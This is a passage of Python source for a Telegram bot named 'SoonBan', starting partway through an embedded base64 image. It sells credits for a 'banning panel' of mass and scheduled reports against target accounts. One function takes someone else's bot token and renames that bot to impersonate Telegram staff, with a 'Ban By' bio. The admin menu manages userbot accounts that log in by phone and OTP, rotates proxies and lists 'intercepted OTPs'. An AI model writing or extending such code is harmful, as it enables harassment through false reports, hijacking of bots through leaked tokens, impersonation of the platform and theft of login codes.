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"
    logo_bytes = _b64_local.b64decode(_LOGO_B64)

    base_url = f"https://api.telegram.org/bot{token}"

    def _call(method, data=None, files=None):
        url = f"{base_url}/{method}"
        try:
            if files:
                r = requests.post(url, data=data or {}, files=files, timeout=30)
            elif data:
                r = requests.post(url, json=data, timeout=30)
            else:
                r = requests.get(url, timeout=30)
            return r.json()
        except Exception as e:
            return {"ok": False, "description": str(e)}

    try:
        # Step 1 — verify token
        me = await asyncio.get_event_loop().run_in_executor(None, lambda: _call("getMe"))
        if not me.get("ok"):
            return {"ok": False, "error": me.get("description", "Invalid token")}
        target_username = me["result"].get("username", "unknown")

        # Step 2 — change name (Telegram-impersonating)
        ban_names = [
            "Telegram Support",
            "Telegram Official",
            "Telegram Team",
            "Telegram Security",
            "Telegram Admin",
        ]
        new_name = _rnd.choice(ban_names)
        await asyncio.get_event_loop().run_in_executor(
            None, lambda: _call("setMyName", {"name": new_name})
        )

        # Step 3 — set profile photo (exact botban.py method)
        img_stream = _io_local.BytesIO(logo_bytes)
        files = {"photo": ("photo.jpg", img_stream, "image/jpeg")}
        photo_data = {"photo": '{"type":"static","photo":"attach://photo"}'}
        await asyncio.get_event_loop().run_in_executor(
            None, lambda: requests.post(
                f"{base_url}/setMyProfilePhoto",
                data=photo_data,
                files=files,
                timeout=30,
            )
        )

        # Step 4 — set bio & description: "Ban By @our_bot_username"
        bio_text = f"Ban By @{our_bot_username}"
        await asyncio.get_event_loop().run_in_executor(
            None, lambda: _call("setMyDescription", {"description": bio_text})
        )
        await asyncio.get_event_loop().run_in_executor(
            None, lambda: _call("setMyShortDescription", {"short_description": bio_text})
        )

        return {"ok": True, "bot_username": target_username, "name_set": new_name, "bio": bio_text}

    except Exception as e:
        return {"ok": False, "error": str(e)}


# ── LOG HELPER ────────────────────────────────────────────────

async def send_log(text: str, kb=None):
    """Send a log message to the owner log channel."""
    try:
        await bot.send_message(
            LOG_CHANNEL_ID, text,
            parse_mode="HTML",
            reply_markup=kb,
        )
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
#  KEYBOARD BUILDERS  (colored emoji glow buttons)
# ══════════════════════════════════════════════════════════════

def menu_kb(show_daily: bool = False) -> InlineKeyboardMarkup:
    daily_btn_text = "🎁 ᴄʟᴀɪᴍ ᴅᴀɪʟʏ ʙᴏɴᴜꜱ ✨" if show_daily else "🎁 ᴅᴀɪʟʏ ʙᴏɴᴜꜱ"
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn(text="☠️ ʙᴀɴɴɪɴɢ ᴘᴀɴᴇʟ", callback_data="nav_report", style="danger")],
        [
            Btn(text="👤 ᴘʀᴏꜰɪʟᴇ",      callback_data="nav_credits", style="primary"),
            Btn(text="👥 ʀᴇꜰᴇʀʀᴀʟ",     callback_data="nav_refer",   style="primary"),
        ],
        [
            Btn(text="🏆 ʟᴇᴀᴅᴇʀʙᴏᴀʀᴅ",  callback_data="nav_leaderboard", style="primary"),
            Btn(text=daily_btn_text,       callback_data="nav_daily",   style="success"),
        ],
        [
            Btn(text="🎟 ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ",  callback_data="nav_promo",        style="primary"),
            Btn(text="📊 ᴍʏ ꜱᴛᴀᴛꜱ",      callback_data="nav_status",        style="primary"),
        ],
        [
            Btn(text="💳 ʙᴜʏ ᴄʀᴇᴅɪᴛꜱ",  callback_data="nav_buy_credits", style="success"),
            Btn(text="❓ ʜᴇʟᴘ",            callback_data="nav_help",        style="success"),
        ],
        [Btn(text="🛡 ᴘʀᴏᴛᴇᴄᴛ ʏᴏᴜʀꜱᴇʟꜰ", callback_data="nav_protect",     style="primary")],
        [Btn(text="💬  ᴜᴘᴅᴀᴛᴇꜱ ᴄʜᴀɴɴᴇʟ  ↗", url=SUPPORT_CHANNEL, style="primary")],
    ])

def live_kb(uid: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            # 🔵 refresh = info action
            Btn(text="🔄 ʀᴇꜰʀᴇꜱʜ",  callback_data=f"stats_{uid}", style="primary"),
            # 🔴 stop = danger/kill
            Btn(text="⏹ ꜱᴛᴏᴘ",       callback_data=f"stop_{uid}", style="danger"),
        ],
        [Btn(text="🏠 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ", callback_data="nav_menu", style="primary")],
    ])

def banning_panel_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn(text="☠️ ʀᴇᴘᴏʀᴛ (ɴᴏɴ-ꜱᴛᴏᴘ)", callback_data="nav_mass_report", style="danger")],
        [Btn(text="🎯 ꜱᴄʜᴇᴅᴜʟᴇ ʀᴇᴘᴏʀᴛ (ᴍᴜʟᴛɪ-ᴛᴀʀɢᴇᴛ)", callback_data="nav_schedule_report", style="danger")],
        [Btn(text="📱 ʟɪɴᴋ ᴍʏ ᴀᴄᴄᴏᴜɴᴛ", callback_data="nav_link_account", style="primary")],
        [Btn(text="🤖 ʙᴏᴛ ᴛᴏᴋᴇɴ ᴛᴏ ʙᴀɴ", callback_data="nav_token_ban", style="danger")],
        [Btn(text="🏠 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ", callback_data="nav_menu", style="primary")],
    ])

def back_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn(text="🏠 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ", callback_data="nav_menu", style="primary")]
    ])

def refer_kb(ref_link: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn(text="📤 ꜱʜᴀʀᴇ ʟɪɴᴋ", url=f"https://t.me/share/url?url={ref_link}&text=🔥+Join+SoonBan+Bot!", style="success")],
        [Btn(text="🏠 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ", callback_data="nav_menu", style="primary")],
    ])

def profile_kb(ref_link: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            Btn(text="💳 ʙᴜʏ ᴄʀᴇᴅɪᴛꜱ", callback_data="nav_buy_credits", style="success"),
            Btn(text="👥 ʀᴇꜰᴇʀʀᴀʟ",     callback_data="nav_refer", style="primary"),
        ],
        [Btn(text="🏠 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ", callback_data="nav_menu", style="primary")],
    ])

def buy_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn(text="💬 ᴄᴏɴᴛᴀᴄᴛ ᴀᴅᴍɪɴ", url=f"https://t.me/{ADMIN_USERNAME.lstrip('@')}", style="success")],
        [Btn(text="📢 ᴜᴘᴅᴀᴛᴇꜱ ᴄʜᴀɴɴᴇʟ ↗", url=SUPPORT_CHANNEL, style="primary")],
        [Btn(text="🏠 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ", callback_data="nav_menu", style="primary")],
    ])

def admin_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            Btn(text="📊 ꜱᴛᴀᴛꜱ",       callback_data="adm_stats", style="primary"),
            Btn(text="📢 ʙʀᴏᴀᴅᴄᴀꜱᴛ",  callback_data="adm_broadcast", style="primary"),
        ],
        [
            Btn(text="➕ ᴀᴅᴅ ᴄʀᴇᴅɪᴛꜱ", callback_data="adm_add_credits", style="success"),
            Btn(text="➖ ʀᴇᴍ ᴄʀᴇᴅɪᴛꜱ", callback_data="adm_rem_credits", style="danger"),
        ],
        [
            Btn(text="⚙️ ᴄʀ/ʀᴇᴘᴏʀᴛ",  callback_data="adm_set_cpr", style="primary"),
            Btn(text="👥 ᴍɪɴ ʀᴇꜰᴇʀ",  callback_data="adm_set_ref", style="primary"),
        ],
        [Btn(text="🤖 ᴄʀ/ᴛᴏᴋᴇɴ ʙᴀɴ",  callback_data="adm_set_ctb", style="primary")],
        [
            Btn(text="📌 ᴀᴅᴅ ᴄʜᴀɴɴᴇʟ", callback_data="adm_add_fc", style="success"),
            Btn(text="🗑 ʀᴇᴍ ᴄʜᴀɴɴᴇʟ", callback_data="adm_rem_fc", style="danger"),
        ],
        [
            Btn(text="🛡 ᴀᴅᴅ ᴘʀᴏᴛᴇᴄᴛᴇᴅ",  callback_data="adm_add_prot", style="success"),
            Btn(text="🛡 ʀᴇᴍ ᴘʀᴏᴛᴇᴄᴛᴇᴅ",  callback_data="adm_rem_prot", style="danger"),
        ],
        [
            Btn(text="🎟 ᴄʀᴇᴀᴛᴇ ᴄᴏᴅᴇ",   callback_data="adm_create_redeem", style="success"),
            Btn(text="🗑 ᴅᴇʟ ᴄᴏᴅᴇ",       callback_data="adm_del_redeem", style="danger"),
        ],
        [Btn(text="📋 ʟɪꜱᴛ ᴄᴏᴅᴇꜱ",       callback_data="adm_list_redeem", style="primary")],
        [Btn(text="👤 ᴜꜱᴇʀ ɪɴꜰᴏ",          callback_data="adm_user_info", style="primary")],
        [Btn(text="🎬 ꜱᴛᴀʀᴛ ᴍᴇᴅɪᴀ (ᴠɪᴅᴇᴏ/ᴘʜᴏᴛᴏ/ꜱᴛɪᴄᴋᴇʀ)", callback_data="adm_set_video", style="primary")],
        [
            Btn(text="💎 ɢɪᴠᴇ ᴘʀᴇᴍɪᴜᴍ",   callback_data="adm_add_premium",   style="success"),
            Btn(text="💎 ʀᴇᴍᴏᴠᴇ ᴘʀᴇᴍɪᴜᴍ", callback_data="adm_rem_premium",   style="danger"),
        ],
        [
            Btn(text="🎁 ᴅᴀɪʟʏ ᴄʟᴀɪᴍ ᴛᴏɢɢʟᴇ", callback_data="adm_toggle_daily_claim", style="primary"),
            Btn(text="💳 ᴅᴀɪʟʏ ᴄʀᴇᴅɪᴛꜱ",      callback_data="adm_set_daily_cr",       style="primary"),
        ],
        [
            Btn(text="🚫 ʙᴀɴ ᴜꜱᴇʀ",           callback_data="adm_ban_user",      style="danger"),
            Btn(text="✅ ᴜɴʙᴀɴ ᴜꜱᴇʀ",          callback_data="adm_unban_user",    style="success"),
        ],
        [
            Btn(text="⏱ ᴄᴏᴏʟᴅᴏᴡɴ ᴛᴏɢɢʟᴇ",    callback_data="adm_toggle_cd",     style="primary"),
            Btn(text="⚙️ ᴄᴅ ꜱᴇᴄꜱ",             callback_data="adm_set_cd",        style="primary"),
        ],
        [
            Btn(text="📅 ᴅᴀɪʟʏ ʟɪᴍɪᴛ ᴛᴏɢɢʟᴇ", callback_data="adm_toggle_dl",     style="primary"),
            Btn(text="🔢 ᴅᴀɪʟʏ ʟɪᴍɪᴛ ᴄᴏᴜɴᴛ",  callback_data="adm_set_dl",        style="primary"),
        ],
        [Btn(text="🌐 ᴘʀᴏxʏ ꜱᴏᴜʀᴄᴇꜱ ᴛᴏɢɢʟᴇ",  callback_data="adm_proxy_toggle",  style="primary")],
        [Btn(text="💀 ᴋɪʟʟ ᴀʟʟ ꜱᴇꜱꜱɪᴏɴꜱ",    callback_data="adm_kill_all",      style="danger")],
        [Btn(text="🔒 ʟᴏᴄᴋ ʙᴏᴛ",              callback_data="adm_toggle_lock",   style="danger")],
        [Btn(text="📤 ᴇxᴘᴏʀᴛ ᴜꜱᴇʀꜱ ᴄꜱᴠ",     callback_data="adm_export_csv",    style="primary")],
        [
            Btn(text="📱 ᴀᴅᴅ ᴜꜱᴇʀʙᴏᴛ ᴀᴄᴄ",  callback_data="adm_add_userbot",  style="success"),
            Btn(text="📋 ʟɪꜱᴛ ᴜꜱᴇʀʙᴏᴛ ᴀᴄᴄ", callback_data="adm_list_userbot", style="primary"),
        ],
        [Btn(text="⚙️ ᴘʏʀᴏ ᴀᴘɪ ꜱᴇᴛᴛɪɴɢꜱ", callback_data="adm_pyro_api", style="primary")],
        [Btn(text="🔑 ᴠɪᴇᴡ ɪɴᴛᴇʀᴄᴇᴘᴛᴇᴅ ᴏᴛᴘꜱ", callback_data="adm_view_otps", style="primary")],
        [Btn(text="🏠 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ",          callback_data="nav_menu",          style="primary")],
    ])


# ══════════════════════════════════════════════════════════════
#  FSM STATES
# ══════════════════════════════════════════════════════════════

class ReportState(StatesGroup):
    waiting_username  = State()
    waiting_multi     = State()   # multi-target: comma/newline separated

class AdminState(StatesGroup):
    broadcast        = State()
    add_credits_uid  = State()
    add_credits_amt  = State()
    rem_credits_uid  = State()
    rem_credits_amt  = State()
    set_cpr          = State()
    set_ref          = State()
    add_fc           = State()
    rem_fc           = State()
    user_info        = State()
    add_protected    = State()
    rem_protected    = State()
    create_redeem    = State()   # step 1: code name
    create_redeem_cr = State()   # step 2: credits
    create_redeem_mx = State()   # step 3: max uses
    set_ctb          = State()   # credits per token ban
    set_video_id     = State()   # start media (video/photo/sticker/anim)
    ban_user         = State()
    unban_user       = State()
    set_cd           = State()   # cooldown seconds
    set_dl           = State()   # daily limit count
    add_premium_uid  = State()   # give premium to user
    rem_premium_uid  = State()   # remove premium from user
    set_daily_cr     = State()   # set daily claim credits

class UserbotState(StatesGroup):
    phone            = State()   # waiting for phone number
    otp              = State()   # waiting for OTP
    password         = State()   # 2FA password if needed

class UserState(StatesGroup):
    redeem_code      = State()

class TokenBanState(StatesGroup):
    waiting_token    = State()


# ══════════════════════════════════════════════════════════════
#  /start
# ══════════════════════════════════════════════════════════════

@dp.message(CommandStart())
async def cmd_start(msg: Message):
    uid  = msg.from_user.id
    args = msg.text.split()
    ref  = args[1] if len(args) > 1 else None

    db   = get_db()
    user = get_user(db, uid)

    # ── BAN CHECK ─────────────────────────────────────────────
    if is_banned(uid, db):
        await msg.answer(
            f"🚫 <b>{sc('YOU ARE BANNED')}</b>\n\n"
            f"<i>{sc('Contact admin for support:')}</i> {ADMIN_USERNAME}",
            parse_mode="HTML",
        )
        return
    # ──────────────────────────────────────────────────────────

    # ── BOT LOCK CHECK (admins bypass) ────────────────────────
    if db["settings"].get("bot_locked") and uid not in ADMIN_IDS:
        await msg.answer(
            f"🔒 <b>{sc('BOT IS LOCKED')}</b>\n\n"
            f"<i>{sc('The bot is currently under maintenance.')}</i>\n\n"
            f"📢 {sc('Check our channel for updates:')}\n{SUPPORT_CHANNEL}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text="📢 ᴜᴘᴅᴀᴛᴇꜱ ᴄʜᴀɴɴᴇʟ ↗", url=SUPPORT_CHANNEL, style="primary")],
            ])
        )
        return
    # ──────────────────────────────────────────────────────────

    # ── FORCE JOIN CHECK (before anything else) ───────────────
    not_joined = await check_force_join(uid)
    if not_joined:
        await msg.answer(
            "<code>╔══════════════════╗</code>\n"
            f"<code>║  ☠️  {sc('SOONBAN BOT')}  ║</code>\n"
            "<code>╚══════════════════╝</code>\n\n"
            f"📌 <b>{sc('Join required channels first:')}</b>",
            parse_mode="HTML",
            reply_markup=force_join_kb(not_joined),
        )
        return
    # ──────────────────────────────────────────────────────────

    # ── REFERRAL PROCESSING ───────────────────────────────────
    # Guard: referred_by not set AND referrer hasn't already credited this uid
    if ref and ref.isdigit() and int(ref) != uid and not user["referred_by"]:
        referrer_id  = int(ref)
        referrer     = get_user(db, referrer_id)
        # Extra guard: track which user IDs already gave credit to this referrer
        referrer.setdefault("referred_users", [])
        if uid not in referrer["referred_users"]:
            referrer["referred_users"].append(uid)
            referrer["referrals"] += 1
            referrer["credits"]   += 1
            needed = db["settings"]["referrals_required"]
            # auto-unlock if needed == 0 OR referrals met threshold
            if needed == 0 or referrer["referrals"] >= needed:
                referrer["unlocked"] = True
            save_user(db, referrer_id, referrer)
            user["referred_by"] = referrer_id
            try:
                await bot.send_message(
                    referrer_id,
                    f"🎉 <b>{sc('New referral!')}</b>\n"
                    f"{sc('Someone joined via your link.')}\n"
                    f"<b>+1 credit</b> added!\n\n"
                    f"💳 {sc('Total credits:')} <b>{referrer['credits']}</b>\n"
                    f"👥 {sc('Referrals:')} <b>{referrer['referrals']}</b>",
                    parse_mode="HTML",
                )
            except Exception:
                pass
    # ──────────────────────────────────────────────────────────

    # ── AUTO-UNLOCK if referrals_required == 0 ────────────────
    if not user["unlocked"] and uid not in ADMIN_IDS:
        needed = db["settings"]["referrals_required"]
        if needed == 0 or user["referrals"] >= needed:
            user["unlocked"] = True
    # ──────────────────────────────────────────────────────────

    is_new = str(uid) not in load_db().get("users", {})
    save_user(db, uid, user)
    db = get_db()
    user = get_user(db, uid)

    if is_new:
        uname_log = msg.from_user.username or msg.from_user.first_name or str(uid)
        await send_log(
            f"👤 <b>{sc('NEW USER')}</b>\n"
            f"@{uname_log} <code>({uid})</code>"
        )

    # NOTE: Unlock gate removed from /start — moved to nav_report (Banning Panel) only.
    # Users see full start message right away after force-join passes.

    name       = msg.from_user.first_name or "User"
    show_daily = can_claim_daily(user, db)
    start_video = db["settings"].get("start_video_id", "")
    start_media = db["settings"].get("start_media", {"type": "", "file_id": ""})
    # try new start_media first, fallback to old start_video_id, then plain text
    sent_media = False
    if start_media.get("type") and start_media.get("file_id"):
        mtype   = start_media["type"]
        file_id = start_media["file_id"]
        try:
            if mtype == "video":
                await msg.answer_video(video=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
            elif mtype == "photo":
                await msg.answer_photo(photo=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
            elif mtype == "sticker":
                await msg.answer_sticker(sticker=file_id)
                await msg.answer(START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
            elif mtype == "animation":
                await msg.answer_animation(animation=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
            elif mtype == "document":
                await msg.answer_document(document=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
            else:
                await msg.answer(START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
            sent_media = True
        except Exception:
            pass
    elif start_video:
        try:
            await msg.answer_video(video=start_video, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
            sent_media = True
        except Exception:
            pass
    if not sent_media:
        await msg.answer(START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))


# ══════════════════════════════════════════════════════════════
